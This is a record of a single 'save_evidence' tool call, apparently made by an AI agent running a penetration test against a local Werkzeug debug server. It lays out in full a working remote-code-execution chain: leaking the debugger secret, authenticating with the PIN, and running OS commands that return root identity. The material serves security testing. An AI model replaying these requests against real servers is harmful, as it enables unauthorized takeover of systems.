# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"pin_auth; debugger exec","evidence_content":"主体 http://127.0.0.1:5003 Werkzeug Debugger（debug=True）。动作1: GET /logout 触发 500 → 暴露调试页面: EVALEX=true、SECRET=\"fkz68cxmQLnILzSEckVf\"、app.py 源码片段。动作2: GET /logout?__debugger__=yes\u0026cmd=pinauth\u0026s=fkz68cxmQLnILzSEckVf\u0026pin=408-441-230（PIN 由容器 docker logs 的 \"Debugger PIN\" 取得）→ 200 {\"auth\":true}，Set-Cookie __wzd6f5932c9a27dc15e0832=1796136295|c933600ddca7。动作3: GET /logout?__debugger__=yes\u0026cmd=__import__('os').popen('id;hostname').read()\u0026frm=140700848421120\u0026s=fkz68cxmQLnILzSEckVf 携带 __wzd Cookie → 200，回显 'uid=0(root) gid=0(root) groups=0(root)\\nbe80086ed193\\n'。含义: 未授权攻击者可经调试控制台在目标容器内以 root 执行任意 Python/系统命令，等同容器完全接管；SECRET 与 PIN 均可从错误页面/容器日志获取。","evidence_id":"web-5003-debug-rce","tool_name":"do_http_request"}
```

